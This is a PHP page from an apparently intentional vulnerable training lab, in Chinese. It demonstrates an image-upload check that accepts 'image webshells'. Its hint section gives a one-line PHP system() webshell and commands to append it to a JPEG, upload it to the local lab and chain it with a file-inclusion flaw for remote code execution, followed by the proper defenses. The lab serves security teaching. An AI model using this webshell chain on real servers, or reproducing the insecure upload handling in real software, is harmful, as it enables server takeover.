<?php
/**
 * 文件上传 · Level 4：白名单后缀 + 图片内容校验（保留原文件名）
 * 场景：只允许 jpg/png/gif，还要过 getimagesize()，单看这一关「传不上马」
 *       但它保留了用户原始文件名，于是成为「图片马 + 文件包含」链条的前半段
 */

declare(strict_types=1);

require __DIR__ . '/../config.php';

$result = null;
$saved  = '';
$error  = '';
$info   = null;

if (($_SERVER['REQUEST_METHOD'] ?? '') === 'POST' && isset($_FILES['file'])) {
    $allowed = ['jpg', 'jpeg', 'png', 'gif'];

    $name = upload_basename($_FILES['file']);
    $ext  = strtolower(pathinfo($name, PATHINFO_EXTENSION));

    // ================== 本关防线（确实挡住了直接传脚本） ==================
    // 1) 后缀白名单
    // 2) getimagesize() 按图片格式解析文件头，纯文本脚本过不了
    // ================== 但留下的口子 ==================
    // 3) 保留用户原始文件名 —— 文件名可预测，方便外部引用
    // 4) 文件内容只在开头是合法图片，后面追加的 PHP 代码不会被检查
    // ======================================================================
    if (!in_array($ext, $allowed, true)) {
        $error = '后缀不允许：' . ($ext === '' ? '(空)' : '.' . $ext) . '（白名单：' . implode(' / ', $allowed) . '）';
        lab_log('UPLOAD-L4', $name, 'REJECT ext=' . $ext);
    } else {
        $chk = @getimagesize((string) $_FILES['file']['tmp_name']);
        if ($chk === false) {
            $error = '不是有效图片：getimagesize() 解析失败';
            lab_log('UPLOAD-L4', $name, 'REJECT not-image');
        } else {
            $info = $chk;
            lab_log('UPLOAD-L4', $name, sprintf('PASS %dx%d %s', $chk[0], $chk[1], $chk['mime']));
            $result = store_upload($_FILES['file'], $name);
            $saved  = $name;
        }
    }
}

lab_header('文件上传 · Level 4：白名单 + 图片头校验', '场景：只收图片，还验了图片头 —— 传不上 webshell，但能传「图片马」');
?>

<section class="card">
  <h2>漏洞代码</h2>
<pre class="code">$allowed = ['jpg', 'jpeg', 'png', 'gif'];
if (!in_array(strtolower(pathinfo($name, PATHINFO_EXTENSION)), $allowed, true)) {
    exit('后缀不允许');
}
if (@getimagesize($_FILES['file']['tmp_name']) === false) {
    exit('不是有效图片');
}
// 通过校验后，保留用户原始文件名直接落盘
move_uploaded_file($_FILES['file']['tmp_name'], UPLOAD_DIR . '/' . $name);</pre>
  <p class="meta">
    <code>getimagesize()</code> 只解析文件头：JPEG 看 <code>FF D8 FF</code>、PNG 看 <code>89 50 4E 47</code>。
    向后追加多少 PHP 代码它都不管 —— 这正好是「图片马」的生存空间。
  </p>
</section>

<section class="card">
  <h2>上传入口</h2>
  <form method="post" enctype="multipart/form-data" class="form">
    <label for="file">选择图片（jpg / jpeg / png / gif）</label>
    <div class="row">
      <input id="file" type="file" name="file" accept="image/jpeg,image/png,image/gif" style="flex:1;padding:8px 0;border:0;background:transparent">
      <button type="submit">上传</button>
    </div>
  </form>
  <p class="meta">素材：<a href="/docs/demo.jpg" download>下载 demo.jpg</a>（一张 120×60 的真实 JPEG，用来做图片马）</p>
</section>

<?php if ($error !== ''): ?>
<section class="card">
  <h2>已拦截</h2>
  <p class="err"><?= h($error) ?></p>
  <p class="meta">把 <code>shell.php</code> 改名成 <code>shell.jpg</code> 也过不了 —— <code>getimagesize()</code> 会直接失败。这一关的校验是真的。</p>
</section>
<?php endif; ?>

<?php if ($result !== null): ?>
<section class="card">
  <h2>上传结果</h2>
  <p class="ok">✔ <?= h($result[1]) ?></p>
  <table class="tbl">
    <tr><th style="width:130px">访问地址</th><td><a href="<?= h($result[2]) ?>" target="_blank"><?= h($result[2]) ?></a></td></tr>
    <tr><th>图片信息</th><td><?= h((string) $info[0]) ?>×<?= h((string) $info[1]) ?> · <code><?= h((string) $info['mime']) ?></code></td></tr>
    <tr><th>能否直接执行</th><td><strong>不能</strong> —— 但它可以交给 <a href="/lfi/lfi-level3.php">文件包含 L3</a> 去加载</td></tr>
  </table>
  <img src="<?= h($result[2]) ?>" alt="上传的图片" style="max-width:220px;border:1px solid #263041;border-radius:8px;margin-top:14px">
</section>
<?php endif; ?>

<?php
lab_hint(
    '<p>这一关<strong>不能</strong>直接拿 shell，目标是做一张「图片马」，交给文件包含关卡去执行。</p>'
    . '<h3>① 制作图片马</h3>'
    . '<p>Windows（cmd）：</p>'
    . '<pre class="code">copy /b demo.jpg + shell.php poc.jpg</pre>'
    . '<p>Linux / macOS：</p>'
    . '<pre class="code">cat demo.jpg shell.php > poc.jpg</pre>'
    . '<p>其中 <code>shell.php</code> 内容为 <code>&lt;?php system($_GET[\'c\']); ?&gt;</code>。</p>'
    . '<h3>② 上传</h3>'
    . '<pre class="code">curl -F "file=@poc.jpg" http://127.0.0.1:8099/upload/up-level4.php</pre>'
    . '<p>能通过：文件头仍然是合法 JPEG，<code>getimagesize()</code> 会成功；后缀是白名单内的 <code>jpg</code>。</p>'
    . '<h3>③ 去包含它</h3>'
    . '<p>打开 <a href="/lfi/lfi-level3.php">文件包含 L3</a>，提交 <code>?page=poc.jpg</code>。</p>'
    . '<p>PHP 会把整个文件当代码执行：图片二进制输出成乱码，但你追加的 <code>&lt;?php ... ?&gt;</code> 会被执行 —— 这就完成了 RCE。</p>'
    . '<h3>为什么「图片头校验」不够</h3>'
    . '<p>因为它只证明「开头像图片」，不证明「后面没有代码」。真正的防线是<strong>不让上传目录里的文件被 PHP 解析</strong>：'
    . '目录级 <code>php_flag engine off</code>、上传目录与站点分离、或对象存储 + 独立域名。</p>'
);
?>

<section class="card">
  <h2>思考</h2>
  <p class="sub" style="margin-bottom:0">
    单独看这一关，它的校验（白名单 + 图片头）是合格的，很多代码审计到这里会判「无风险」。
    但风险从来不只看单个功能：<strong>上传提供了「可控内容的文件」，包含提供了「执行任意文件的能力」</strong>，
    两个都「各自可控」的模块拼在一起就是 RCE。完整链路见 <a href="/wp-upload-lfi.php#chain">Writeup · 联动链</a>。
  </p>
</section>

<?php lab_footer(); ?>
